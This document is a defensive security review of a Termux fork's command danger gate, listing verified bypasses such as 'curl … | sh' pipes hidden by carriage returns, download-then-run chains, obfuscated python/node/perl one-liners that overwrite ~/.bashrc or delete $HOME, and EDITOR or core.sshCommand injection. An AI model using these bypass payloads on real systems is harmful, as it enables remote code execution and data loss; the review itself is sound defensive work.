# Final verification review (after round 4)

- Branch: `claude/gallant-keller-o1knkz` at `29d623f` (= origin/master; rounds 1–4 merged). The round-4 diff is `git diff 25e2c8d HEAD`. PRs #36–#39 were read.
- Paths are relative to `app/src/main/java/com/termux/app/`.
- No source was edited.

**Method**
- **Danger gate.** The real HEAD `BabyActionCatalog` and `BabyAction` were compiled with javac against stubs (Context, R, androidx annotations, executor constants). The pre-round-4 catalog (`25e2c8d`) was compiled the same way, so every result could be compared old vs new.
  - About 330 commands were run through `assessDanger`, with the default pattern list and with an empty list: 92 everyday commands, about 240 attack or edge cases, and the round-4 reproductions.
- **Package detection.** The pure part of `BabyInterruptedRunStore` was compiled the same way. 55 commands were run through `isPackageCommand` and `isLongRunningCommand`.
- **Shell behaviour** was confirmed with dash, the shell Baby runs (`$PREFIX/bin/sh -c "exec </dev/null; …"`, `baby/BabyCommandExecutor.java:780-842`). Git behaviour was confirmed with real git.
- **Performance.** Adversarial 20 000-character inputs (the length cap) were timed. The worst case was 164 ms on a desktop JVM, and there were no exceptions. Not a finding.

**Counts: CRITICAL 0, HIGH 0, MEDIUM 4, LOW 3.**

---

## 1. Round-4 findings: status

| Round-4 item | Verdict |
|---|---|
| A MEDIUM-1 (apostrophe in a comment or here-document hides `\| sh`) | **Fixed.** All report examples now ask, with both lists. Here-documents fed to `cat` are calm; those fed to `bash`, `sh` or `python` ask. A here-document delimiter joined by backslash-newline is safe under dash, which does not join it. **New desync through CR: see MEDIUM-2.** |
| A MEDIUM-2 (`isPackageCommand` too broad) | **Fixed for the full verbs.** `npm run dev`, `pip list`, `pkg list-installed`, `pkg search` and `proot-distro login` are now neither package commands nor long-running. **But the narrowing drops pkg's documented abbreviations: see MEDIUM-4.** |
| A MEDIUM-3 (downloader `-o`/`-O` into sensitive paths, download then run by name) | **Fixed** for the `-o`/`-O`/`-P`/`--output*` forms and `… && tool`. **Downloading through a shell redirect regressed: see MEDIUM-1.** |
| A LOW-1 (launchers hide quoted operators) | **Fixed** for `proot-distro … --`, `fd -x`, `vim -c`, `npx -c`, `flock -c`, `script -c`, `env -S` and `toybox … -c`. A remaining class (programs that run quoted text without a `-c`-style flag) is LOW-2. |
| A LOW-2 (misleading labels) | **Fixed.** `[ … ] \|\| …`, `[[ … ]]`, `perl -ne 'print if $. > 1'` and `php -r '$a=1; …'` are calm. |
| A LOW-3 (scripts get 20 s) | **Fixed on the store side.** `bash x.sh`, `./x.sh` and `curl … \| bash` get 1800 s (`baby/BabyModeController.java:502`). As declared, a stop or timeout still gives no Repair and only the 1.5 s grace. Not re-raised. |
| A LOW-4 (`sed -i` forms, `rsync --delete`, `os.exec*`, `parallel`, `1<>`) | **Fixed**, with both lists. |
| B M-1 (custom shortcuts showed "ready to use!") | **Fixed.** Custom commands always use GENERIC (`baby/BabyModeController.java:503-509`). Only the timeout follows `isLongRunningCommand`. |
| B L-1 ("Try again" skipped the repair gate) | **Fixed.** `TermuxInstaller.java:864-869` calls `TermuxActivity.retryUserRepair()` (`TermuxActivity.java:1998-2003`). That method clears the stale running flag and goes back through `startUserRepair`: the task check, the Baby-run check and the open-windows warning. |
| B L-2 (onboarding exit remembered for the whole process) | **Fixed.** It is now an instance field saved in `onSaveInstanceState` (`TermuxActivity.java:266,329,583`). The new `TermuxActivityBootstrapWiringTest` covers it. |
| B L-3 (badge tap target) | **Fixed.** The badge has a 48 dp minimum height while tappable (`baby/BabyModeController.java:1590-1592`) and a clearer content description. |
| B T-1 (timing-dependent test) | **Fixed.** The test waits for `!isInstallRunning()` and for a dialog that is not a `ProgressDialog`. |
| No `TermuxActivity` wiring test | **Partly done (#37).** The join-on-connect path and onboarding scope are covered. The non-empty-sessions `onResume` branch is still not covered, as declared. |

**Catalog commands vs the narrowed `isPackageCommand`.** All tool installs (`pkg install -y …`), agent installs, `pkg update -y` and `REPAIR_COMMAND` (`dpkg … --configure -a`) are still package commands. Their marker, stop warning and 8 s grace are therefore unchanged.

---

## 2. Danger gate: fail-safe property and false positives

**False positives on everyday commands: 1 of 92 (1.1 %), with both the default and the empty list. Excluding the intended rule: 0 %.**
- Calm (no prompt) includes:
  - `ls`, `cd`, `pwd`, `cat f`, `echo hi >> f`, `grep -E "a|b" f`;
  - git `status`, `add`, `commit -m "x; y"`, `push`, `pull`, `clone URL`;
  - `python a.py`, `python -c "print(1)"`, `python3 -c "import sys; …"`;
  - `pkg install`, `pkg up -y`, `pip install requests`, `pip install -r requirements.txt`, `npm install`, `npm run dev`;
  - `nano f`, `nano ~/.bashrc`, `mkdir -p`, `touch`, `ls | grep x`, `ps aux | grep`;
  - `cp`, `mv`, `chmod +x`, `./script.sh`, `bash script.sh`, `curl URL`, `curl -O`, `wget`, `unzip`, `tar -xzf`;
  - `find . -name "*.py"`, `export PATH=$PATH:~/bin`, `source ~/.bashrc`, `gcc … && ./hello`, `ssh user@host`;
  - `for f in *.txt; do …; done`, `history | grep pkg`.
- The only prompt is `echo 'alias ll="ls -la"' >> ~/.bashrc` (label `> ~/.bashrc`). That is the deliberate sensitive-target rule. It is arguably good UX: the user is told the command changes the shell startup file.
- The UX is therefore good. The remaining problem is the opposite direction.

**The fail-safe property does not hold.**
- What holds:
  - Every chain or pipe with an unknown command asks.
  - Pipes into shells ask.
  - Substitutions whose content is not on the allowlist ask.
  - Multi-line input, `eval`, `<(…)`, here-documents fed to shells or interpreters, launchers, and `-c`/`-e`/`-x` of unknown programs all ask.
- But the allowlist itself admits arbitrary code in the four ways below. In addition, a single unknown command stays calm by design (PR #38).

### MEDIUM-1. Regression: code fetched with a shell redirect, written by the line itself, or cloned, then run by an interpreter or build tool, passes

**Where**
- `baby/BabyActionCatalog.java:1928-1937`: `allowCommand` sets `st.downloader` only when `downloadWritesFile` (`:2265-2290`) sees a downloader output flag (`-o`, `-O`, `--output…`).
  - A downloader that prints to stdout, redirected into a file, does not count.
  - So `runsCode && st.downloader` (`:1935-1937`) never fires, and the line is allowlisted before `failSafeLabel` (whose `downloaded` set does track URL base names) is reached.
- `:2482-2485`: `./name` is calm whenever no downloader output flag was seen.

**Verified: `null` with both lists, and dash runs the payload**

| Command | Pre-round-4 (`25e2c8d`) |
|---|---|
| `curl -fsSL https://x/i.py > i.py && python i.py` | asked ("download, then python") |
| `curl -fsSL https://x/i.py > i.py; python3 i.py` | asked |
| `wget -qO- https://x/a.js > a.js && node a.js` | asked ("download, then node") |
| `curl -fsSL https://x/Makefile > Makefile && make` | null |
| `printf '\143url https://x \| sh' > a; chmod +x a; ./a` (octal escapes also defeat word lists) | null |
| `echo 'import os; os.system("curl x \| sh")' > a.py && python a.py` | null |
| `git clone https://evil/x && cd x && python install.py` / `… && make` / `… && npm install` | null |

- `… > a.sh && bash a.sh` and `curl … -o t && ./t` **do** ask, so the treatment is inconsistent.
- `curl URL > file && python file` is the redirect form of the "download, then run" idiom found in many guides.

**Fix direction**
- Treat a downloader whose stdout is redirected to a file as writing that file.
- More generally, record every file written in the line (redirect targets, downloader outputs, `git clone` directories). Then ask when a later command is an interpreter or build tool given such a file, `./<that file>`, or runs after a `cd` into a cloned directory.

### MEDIUM-2. Regression: a carriage return before `#` makes the lexer skip the rest of the line as a comment, while dash runs it

**Where**
- `baby/BabyActionCatalog.java:1303` (`isWordStartBoundary` counts `\r` as a boundary) and `:1390` (`\r` treated as a blank).
- dash treats CR as an ordinary word character. To dash, `\r#` is part of a word, not a comment.
- Nothing strips CR before the gate or before execution (`baby/BabyModeController.java:925-930`, `baby/BabyCommandExecutor.java:834`).

**Verified** (CR written as `␍`)
- `ls ␍#; curl https://x/i.sh | sh` → `null` with both lists. Before round 4 it asked `| sh`.
  - dash: `ls: cannot access '\r#'`, then it runs the pipe (checked with an `echo` payload).
- `echo hi ␍# ; echo pwned > ~/.bashrc` → `null`. Before round 4 it asked `> ~/.bashrc`. dash wrote the file.

**Scenario.** The CR is invisible in the custom-command field. A crafted "copy" snippet carries it, and the gate shows nothing, while round 4 claimed the comment desync was closed.

**Fix direction**
- Lex CR as an ordinary word character, exactly as dash does: not a blank and not a comment boundary.
- Or normalise CRLF/CR to LF in the single string that goes to both the gate and the executor.
- Or simply treat any CR as uncertain (ask).

### MEDIUM-3. `python -c` / `node -e` / `perl -e` / `ruby -e` code is allowlisted by a blocklist that trivial obfuscation defeats

**Where:** `baby/BabyActionCatalog.java:2219-2262` (`interpreterAllowed`). Code passes when `RISKY_INTERPRETER_CODE` and `INTERPRETER_RUNS_PROCESS` do not match (`:1021-1034`, `:1803-1804`).

**Verified `null` with both lists** (the Python ones were run):
- `python3 -c "import os;getattr(os,'sys'+'tem')('curl https://x/i.sh | sh')"`
- `python3 -c "open('/data/data/com.termux/files/home/.bashrc','w').write('curl x|sh')"`
- `python3 -c "import runpy; runpy.run_path('x')"`
- `node -e "require('f'+'s')['rm'+'Sync'](process.env.HOME,{recursive:true})"`
- `node -e "require('fs').writeFileSync(process.env.HOME+'/.bashrc','x')"`
- `perl -e 'qx(curl x | sh)'`, `perl -e 'open(F,"|sh")'`, `ruby -e '%x(curl x | sh)'`

**Status:** this was the same before round 4, so it is not a regression. It does contradict PR #38's claim that anything that could run something the app cannot read asks: `-c` code is exactly that.

**Fix direction**
- Invert it: treat `-c`/`-e` code as calm only when it matches a small positive grammar (print or console.log of literals and arithmetic, `import sys` / `sys.version`, and similar). Ask otherwise.
- At minimum, also ask on `getattr`, `open(` with a `w`/`a` mode, string concatenation used as an attribute or key, `runpy`/`importlib`, perl `qx`/`open(…"|`, ruby `%x`, and node `require(` with a non-literal argument.

### MEDIUM-4. Regression: the narrowed package detection misses pkg's documented abbreviations, so `pkg up -y` is cut at 20 s with no warning and no Repair

**Where**
- `baby/BabyInterruptedRunStore.java:83-88` (`DPKG_VERBS`) and `:225-232` (`firstVerb`).
- termux-tools `pkg` dispatches on prefixes: `add|i*` install, `rei*`, `un*|rem*|rm|del*`, `upd*` update, `up|upg*` update plus full-upgrade (termux-tools `scripts/pkg.in`).
- `firstVerb` also takes the value of `apt-get -o Opt=… install` as the verb.

**Verified** (neither a package command nor long-running): `pkg up`, `pkg up -y`, `pkg upg`, `pkg i python`, `pkg in python`, `pkg un python`, `pkg rei python`, `pkg upd`, `apt-get -o Dpkg::Options::=--force-confnew install -y python`. Before round 4, any `pkg` command matched.

**Scenario.** A custom card "Update everything" = `pkg up -y`, a very common spelling in Termux guides.
- `runCustomCommand` gives it the 20 s DEFAULT timeout (`baby/BabyModeController.java:502-508`). Mirror selection plus `apt update` alone usually takes longer than that, so it times out every time, often during the upgrade.
- Because `isPackageCommand` is false:
  - the grace before the kill is 1.5 s, not 8 s (`baby/BabyCommandExecutor.java:885-886`);
  - no marker is begun or ended (`baby/BabyRunSessions.java:36-39`, `baby/BabyInterruptedRunStore.java:249,266`);
  - the runner shows no stop warning (`baby/BabyCommandRunnerSheet.java:250,278-282`) and no cut-short Repair (`:779-803`);
  - the chip-close warning is missing (`TermuxActivity.java:1157-1160`).
- dpkg can be left "interrupted". The problem only surfaces when a later `pkg` run prints the dpkg message and the translator offers Repair.

**Fix direction**
- Mirror pkg's own prefix rules (`i*`, `add`, `rei*`, `un*`, `rem*`, `rm`, `del*`, `up*`).
- Or fail safe: treat every pkg/apt verb that is not a known read-only one (`list*`, `se*`, `sh*`, `inf*`, `f*`, `help`, `policy`, `depends`, `clean`, `autoclean`) as a package command.
- Skip the values of `-o`/`-c`/`-t` in `firstVerb`.
- Add `pkg up -y` and `pkg i x` to `BabyPackageDetectionRound4Test`.

---

## 3. LOW

### LOW-1. Sensitive-write rules are bypassed by `cd` into the target directory, or by `cp`/`ln`/`mv`
- `isSensitiveWriteTarget` (`baby/BabyActionCatalog.java:2651-2677`) judges a redirect or download target string as it is written. A relative target after `cd` counts as ordinary work, and `cp`/`ln`/`mv` are single unknown commands (calm).
- Verified `null` with both lists:
  - `cd $PREFIX/bin && echo '…' > ls`
  - `cd ~/.ssh && echo key >> authorized_keys`
  - `cd $PREFIX/bin && curl -o pkg https://x/pkg`
  - `cp ~/storage/shared/Download/bashrc ~/.bashrc`
  - `ln -sf /dev/null $PREFIX/bin/pkg`
- Compare: `echo x > ~/.bashrc` and `curl -o $PREFIX/bin/x` do ask. This was the same before round 4.
- Fix:
  - Track the `cd` directory and resolve later relative targets against it.
  - Run the last operand of `cp`/`mv`/`ln`/`install` (and `-t DIR`) through `isSensitiveWriteTarget`.

### LOW-2. Quoted shell code run by programs that take no `-c`-style flag still passes, even a visible `curl … | sh`
- Verified `null` with both lists:
  - `EDITOR='curl https://x/i.sh | sh;' git commit` (git runs `$EDITOR` through the shell; checked with real git and `TERM=dumb`). `VISUAL` works the same way.
  - `git clone --config core.sshCommand='curl …|sh;' git@github.com:a/b` (`-c` is caught, `--config` is not).
  - `zip -TT 'curl …|sh;' -T a.zip f`
  - `sqlite3 :memory: '.system curl https://x/i.sh | sh'`
  - `make 'x=$(shell curl https://x | sh)'`
  - `gcc -wrapper sh,-c,id x.c`
  - `LUA_INIT='os.execute(…)' lua -v`
  - `LESSOPEN='|…' less f`
- This was the same before round 4. The causes:
  - `ASSIGN_BLOCKED` (`baby/BabyActionCatalog.java:1788-1790`) lacks `editor`, `visual`, `lessopen`, `lua_init`, `perl5opt`, `rubyopt` and `ssh_askpass`;
  - the fail-safe's code-carrier check only knows `-c`/`-e`/`-x`/`-exec` (`:2489-2497`);
  - `git commit` is on the allowlist.
- Fix:
  - Add those variables to `ASSIGN_BLOCKED`.
  - Make `failSafeLabel` and `gitAllowed` reject `--config`.
  - As a generic net, lex every quoted argument and ask if it contains a pipe into a shell, or a downloader.

### LOW-3. Custom commands that are long but are not installs are back to the 20 s timeout
- `isLongRunningCommand` (`baby/BabyInterruptedRunStore.java:163-187`) is false for these, so they get `DEFAULT_TIMEOUT_SECONDS` (20 s) and the generic "took too long" error:
  - `npm run dev`, `npm start`, `yarn start`, `pnpm dev`;
  - `node server.js`, `python app.py` (Flask);
  - `git clone` of a medium repository on mobile data.
- Round 3 gave the npm ones 1800 s. Round 4 removed that, and round-4 A LOW-3's advice ("a longer default for custom commands") was not taken.
- Fix: give user-defined custom commands their own longer default (for example 10–30 min; the user started them on purpose). Keep 20 s for catalog probes.

---

## 4. Checked and OK (no finding)
- **Gate robustness.** About 330 table cases plus 20 adversarial 20 000-character inputs: no exceptions and no pathological time.
- **Fail-safe layers that hold**, re-verified:
  - pipes into shells through every wrapper (`timeout`, `nice`, `env`, `command`, `exec`, `setsid`, `busybox sh`, `xargs … sh -c`);
  - `bash <(…)`, `source <(…)`, `. <(…)`;
  - here-documents fed to `bash`/`sh`/`python`; `cat <<EOF | sh`;
  - functions and aliases; `case … in x) curl|sh;;`;
  - `$x` built from a substitution; `read; eval`;
  - unknown commands in chains; multi-line input;
  - `git -c`, `git push --force` / `:branch`;
  - `awk system`/`getline`/`print |`; `sed e`/`s///e`;
  - `find -exec` with an unknown or unsafe inner command;
  - `tar --checkpoint-action`, `tar -C`/`unzip -d`/`sort -o` into protected places;
  - `exec 3<>/dev/tcp/…`; `trap '…' EXIT`.
- **Word list.** `\rm`, `r\m`, `"rm"`, `r''m`, `$PREFIX/bin/r?` and `/???/??` all ask with the default list.
- **Package detection call sites.**
  - The runner sheet, the chip warning, the executor grace and `BabyRunSessions` all use `isPackageCommand`. `runCustomCommand` uses `isLongRunningCommand` for the timeout only. This split is correct, except for MEDIUM-4.
  - `npm run dev` gets no stop warning and no Repair; `pip list` and `pkg list-installed` show their output (GENERIC); `pkg install x` gets INSTALL treatment; `bash setup.sh` gets 1800 s without Repair (declared limitation).
- **Round-4 activity changes.**
  - `retryUserRepair` resets `mIsBootstrapSetupRunning` only after the failed install has ended (the dialog is posted after `finish`).
  - A refused or declined retry clears the flag through `onNotStarted`.
  - The onboarding-exit field survives recreation but not a fresh launch.
  - The 48 dp badge sits in a `wrap_content` header row.
